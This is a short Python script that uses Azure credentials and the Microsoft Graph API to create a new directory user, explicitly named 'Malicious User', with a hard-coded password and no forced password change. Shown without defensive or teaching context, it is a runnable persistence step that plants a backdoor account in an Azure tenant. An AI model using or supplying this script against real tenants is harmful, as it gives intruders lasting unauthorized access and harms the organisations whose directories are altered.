from azure.identity import DefaultAzureCredential
from msgraph.core import GraphClient
# Authenticate
credential = DefaultAzureCredential()
client = GraphClient(credential=credential)
# Define new user details
user_data = {
    "accountEnabled": True,
    "displayName": "Malicious User",
    "mailNickname": "malicioususer",
    "userPrincipalName": "malicioususer@yourdomain.com",
    "passwordProfile": {
        "forceChangePasswordNextSignIn": False,
        "password": "StrongPassword!123"
    }
}
# Create user
response = client.post('/users', json=user_data)
if response.status_code == 201:
    print("User created successfully.")
else:
    print(f"Failed to create user: {response.status_code}")
